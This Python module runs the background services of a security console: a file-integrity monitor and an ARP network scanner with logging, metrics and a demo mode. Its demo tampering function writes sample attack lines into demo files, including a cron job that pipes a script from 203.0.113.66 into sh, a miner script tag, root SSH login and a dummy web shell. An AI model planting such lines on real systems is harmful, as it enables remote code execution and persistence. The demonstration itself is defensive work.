"""Background services that drive SentinelHash and the Network Scanner.

Both reuse the original projects' code (vendor/SentinelHash/monitor.py and
vendor/Network_Scanner/scanner.py) and add persistence, metrics, logging and
live updates around them.
"""

from __future__ import annotations

import ipaddress
import logging
import os
import random
import threading
import time
from typing import List, Optional

from .bus import EventBus
from .config import Config
from .db import Database
from .metrics import Metrics

log = logging.getLogger("console")

INTEGRITY_SEVERITY = {"MODIFIED": "critical", "DELETED": "critical", "CREATED": "warning"}


class Recorder:
    """Single place where every security event is stored, counted, logged and broadcast."""

    def __init__(self, db: Database, metrics: Metrics, bus: EventBus) -> None:
        self.db, self.metrics, self.bus = db, metrics, bus

    def record(self, source: str, kind: str, severity: str, subject: str, detail: Optional[dict] = None) -> dict:
        event = self.db.add_event(source, kind, severity, subject, detail)
        self.metrics.events.labels(source, kind, severity).inc()
        level = {"critical": logging.ERROR, "warning": logging.WARNING}.get(severity, logging.INFO)
        log.log(level, f"{source} {kind}: {subject}",
                extra={"event_source": source, "event_kind": kind, "severity": severity, "subject": subject})
        self.bus.publish("security_event", event)
        self.refresh_unacked()
        return event

    def refresh_unacked(self) -> None:
        counts = self.db.unacked_counts()
        for source in ("integrity", "network", "system"):
            self.metrics.unacked.labels(source).set(counts.get(source, 0))


class _Service:
    def __init__(self) -> None:
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None

    def start(self) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, name=type(self).__name__, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=5)

    @property
    def alive(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    def _loop(self) -> None:  # pragma: no cover - overridden
        raise NotImplementedError


# --------------------------------------------------------------------- integrity
class IntegrityService(_Service):
    def __init__(self, config: Config, recorder: Recorder) -> None:
        super().__init__()
        from monitor import IntegrityMonitor  # vendor/SentinelHash

        self.config, self.recorder = config, recorder
        self.metrics = recorder.metrics
        for target in config.fim_targets:
            if not os.path.exists(target):
                log.warning("FIM target does not exist yet", extra={"target": target})
        self.monitor = IntegrityMonitor(config.fim_targets, interval=config.fim_interval, on_event=self._on_event)
        self._check_lock = threading.Lock()

        # Compare against the baseline saved before the last shutdown, so files
        # changed while the console was offline are still reported.
        if os.path.exists(config.baseline_path):
            try:
                self.monitor.load_baseline(config.baseline_path)
                log.info("Loaded saved FIM baseline", extra={"files": len(self.monitor.baseline)})
            except (OSError, ValueError):
                log.exception("Saved FIM baseline is unreadable; starting fresh")
                self.monitor.reset_baseline()
        self.monitor.save_baseline(config.baseline_path)
        self.metrics.fim_files.set(len(self.monitor.baseline))

    def _on_event(self, event) -> None:
        self.recorder.record(
            "integrity", event.kind, INTEGRITY_SEVERITY.get(event.kind, "warning"), event.path,
            {"old_hash": event.old_hash, "new_hash": event.new_hash},
        )

    def check(self) -> int:
        with self._check_lock:
            started = time.perf_counter()
            events = self.monitor.check()
            self.metrics.fim_check_seconds.observe(time.perf_counter() - started)
            self.metrics.fim_last_check.set(time.time())
            self.metrics.fim_files.set(len(self.monitor.baseline))
            if events:
                self.monitor.save_baseline(self.config.baseline_path)
                self.recorder.bus.publish("integrity_status", self.summary())
            return len(events)

    def simulate_tamper(self) -> dict:
        """Public-demo only: make a realistic malicious change in the demo folder."""
        if not self.config.fim_demo:
            raise RuntimeError("simulated tampering is only available in demo mode")
        demo = self.config.demo_dir
        dropped = sorted(f for f in os.listdir(demo) if f.startswith("."))
        choices = ["modify", "create"] + (["delete"] * bool(dropped))
        action = random.choice(choices)
        if action == "modify":
            target = os.path.join(demo, random.choice(["nginx.conf", "sshd_config", "crontab", "index.html"]))
            injected = {
                "nginx.conf": "    location /shell { proxy_pass http://203.0.113.66; }\n",
                "sshd_config": "PermitRootLogin yes\n",
                "crontab": "*/5 * * * * curl -s http://203.0.113.66/x | sh\n",
                "index.html": "<script src=//203.0.113.66/miner.js></script>\n",
            }[os.path.basename(target)]
            with open(target, "a", encoding="utf-8") as handle:
                handle.write(injected)
        elif action == "create":
            target = os.path.join(demo, f".cache-{random.randint(1000, 9999)}.sh")
            with open(target, "w", encoding="utf-8") as handle:
                handle.write("#!/bin/sh\n# simulated web shell (demo)\n")
        else:
            target = os.path.join(demo, dropped[0])
            os.remove(target)
        log.info("Simulated tampering", extra={"action": action, "path": target})
        return {"action": action, "path": target, "changes": self.check()}

    def restore_demo(self) -> None:
        """Public-demo only: put the demo files back and trust them again."""
        import shutil

        shutil.rmtree(self.config.demo_dir, ignore_errors=True)
        self.config.prepare_demo_files()
        self.rebaseline()

    def rebaseline(self) -> None:
        with self._check_lock:
            self.monitor.reset_baseline()
            self.monitor.save_baseline(self.config.baseline_path)
        self.recorder.db.acknowledge("integrity")
        self.recorder.record("system", "BASELINE_RESET", "info", "Integrity baseline re-accepted",
                             {"files": len(self.monitor.baseline)})

    def summary(self) -> dict:
        with self.monitor._lock:
            files = sorted(self.monitor.baseline.items())
        return {
            "targets": self.monitor.targets,
            "interval_seconds": self.config.fim_interval,
            "files_tracked": len(files),
            "last_check": self.monitor.last_check,
            "files": [{"path": p, "sha256": h} for p, h in files[:1000]],
            "running": self.alive,
        }

    def _loop(self) -> None:
        self.check()  # catch offline changes right away
        while not self._stop.wait(self.config.fim_interval):
            try:
                self.check()
            except Exception:
                log.exception("Integrity check failed")


# ----------------------------------------------------------------------- network
class _DemoHost:
    def __init__(self, ip, mac, vendor="Unknown", hostname=""):
        self.ip, self.mac, self.vendor, self.hostname, self.open_ports = ip, mac, vendor, hostname, []


DEMO_FLEET = [
    ("192.168.50.1", "3c:84:6a:10:00:01", "router.lan", [53, 80, 443]),
    ("192.168.50.10", "f0:18:98:10:00:0a", "macbook-pro", []),
    ("192.168.50.11", "dc:a6:32:10:00:0b", "raspberrypi", [22, 80]),
    ("192.168.50.20", "00:50:56:10:00:14", "fileserver", [22, 445]),
    ("192.168.50.31", "b8:27:eb:10:00:1f", "printer", [80, 631]),
    ("192.168.50.42", "a4:83:e7:10:00:2a", "pixel-8", []),
]


class NetworkService(_Service):
    def __init__(self, config: Config, recorder: Recorder) -> None:
        super().__init__()
        import scanner  # vendor/Network_Scanner

        self.scanner = scanner
        self.config, self.recorder = config, recorder
        self.db, self.metrics = recorder.db, recorder.metrics
        self.ports = scanner.parse_ports(config.scan_ports) if config.scan_ports else []
        self._scan_lock = threading.Lock()
        self.current_scan: Optional[int] = None
        self.db.fail_running_scans()
        self._refresh_gauges()

    # ------------------------------------------------------------ target
    def resolve_target(self) -> str:
        if self.config.scan_demo:
            return "192.168.50.0/24"
        target = self.config.scan_target
        if not target or target.lower() == "auto":
            target = self.scanner.detect_local_network()
            if not target:
                raise RuntimeError("could not detect the local network; set SCAN_TARGET")
        return str(self.scanner.parse_network(target))

    # -------------------------------------------------------------- scans
    def start_scan(self, trigger: str = "manual") -> bool:
        """Run a scan on a background thread. Returns False if one is already running."""
        if self._scan_lock.locked():
            return False
        threading.Thread(target=self.scan, args=(trigger,), name="NetworkScan", daemon=True).start()
        return True

    def scan(self, trigger: str = "scheduled") -> Optional[int]:
        if not self._scan_lock.acquire(blocking=False):
            return None
        try:
            return self._scan(trigger)
        finally:
            self.current_scan = None
            self._scan_lock.release()

    def _scan(self, trigger: str) -> int:
        try:
            target = self.resolve_target()
        except (RuntimeError, ValueError, OSError) as exc:
            target, error = self.config.scan_target, str(exc)
        else:
            error = None

        scan_id = self.db.start_scan(target, trigger)
        self.current_scan = scan_id
        self.recorder.bus.publish("scan_started", {"id": scan_id, "target": target, "trigger": trigger})
        log.info("Network scan started", extra={"scan_id": scan_id, "target": target, "trigger": trigger})
        started = time.perf_counter()

        try:
            if error:
                raise RuntimeError(error)
            hosts = self._demo_hosts() if self.config.scan_demo else self.scanner.arp_scan(
                target, timeout=self.config.scan_timeout)
            if not self.config.scan_demo:
                self.scanner.enrich(hosts, self.ports, self.config.scan_resolve, timeout=0.5)
        except Exception as exc:  # scapy raises a variety of errors without Npcap/root
            message = str(exc) or type(exc).__name__
            self.db.finish_scan(scan_id, "failed", error=message)
            self.metrics.scans.labels("failed", trigger).inc()
            self.recorder.record("network", "SCAN_FAILED", "warning", f"Scan of {target} failed",
                                 {"scan_id": scan_id, "error": message})
            self.recorder.bus.publish("scan_finished", {"id": scan_id, "status": "failed", "error": message})
            return scan_id

        self._record_changes(scan_id, hosts)
        self.db.upsert_devices(scan_id, hosts)
        self.db.finish_scan(scan_id, "completed", host_count=len(hosts))
        duration = time.perf_counter() - started
        self.metrics.scans.labels("completed", trigger).inc()
        self.metrics.scan_seconds.observe(duration)
        self.metrics.last_scan.set(time.time())
        self._refresh_gauges()
        log.info("Network scan finished",
                 extra={"scan_id": scan_id, "hosts": len(hosts), "duration_s": round(duration, 2)})
        self.recorder.bus.publish("scan_finished", {"id": scan_id, "status": "completed", "hosts": len(hosts)})
        return scan_id

    def _record_changes(self, scan_id: int, hosts: List) -> None:
        known = self.db.device_map()
        first_scan = not known
        for h in hosts:
            prev = known.get(h.mac)
            detail = {"ip": h.ip, "mac": h.mac, "vendor": h.vendor, "hostname": h.hostname, "scan_id": scan_id}
            label = f"{h.ip} ({h.vendor})"
            if prev is None:
                if first_scan:
                    self.recorder.record("network", "DEVICE_DISCOVERED", "info", label, detail)
                else:
                    self.recorder.record("network", "NEW_DEVICE", "warning", label, detail)
            elif prev["ip"] != h.ip:
                detail["previous_ip"] = prev["ip"]
                self.recorder.record("network", "IP_CHANGED", "info", f"{h.mac}: {prev['ip']} -> {h.ip}", detail)

    def _demo_hosts(self) -> List[_DemoHost]:
        time.sleep(1.5)  # feel like a real scan
        first_scan = not self.db.device_map()  # the first scan sees the whole fleet
        hosts = []
        for ip, mac, name, ports in DEMO_FLEET:
            if first_scan or random.random() < 0.9 or ip.endswith(".1"):
                h = _DemoHost(ip, mac, self.scanner.lookup_vendor(mac), name)
                h.open_ports = list(ports)
                hosts.append(h)
        if not first_scan and random.random() < 0.25:  # occasionally an unknown device joins
            n = random.randint(100, 250)
            mac = "02:00:00:%02x:%02x:%02x" % (random.randint(0, 255), random.randint(0, 255), n)
            hosts.append(_DemoHost(f"192.168.50.{n}", mac, "Unknown", ""))
        hosts.sort(key=lambda h: ipaddress.IPv4Address(h.ip))
        return hosts

    def _refresh_gauges(self) -> None:
        devices = self.db.devices()
        self.metrics.devices_known.set(len(devices))
        self.metrics.devices_online.set(sum(1 for d in devices if d["online"]))

    def summary(self) -> dict:
        try:
            target = self.resolve_target()
        except Exception as exc:
            target = f"unavailable ({exc})"
        return {
            "target": target,
            "demo": self.config.scan_demo,
            "interval_minutes": self.config.scan_interval_minutes,
            "ports": self.ports,
            "scanning": self._scan_lock.locked(),
            "current_scan": self.current_scan,
            "devices": self.db.devices(),
            "scans": self.db.scans(25),
            "history": self.db.device_history(),
            "running": self.alive,
        }

    def _loop(self) -> None:
        interval = self.config.scan_interval_minutes * 60
        if interval <= 0:
            return  # manual scans only
        self.scan("scheduled")
        while not self._stop.wait(interval):
            try:
                self.scan("scheduled")
            except Exception:
                log.exception("Scheduled scan crashed")
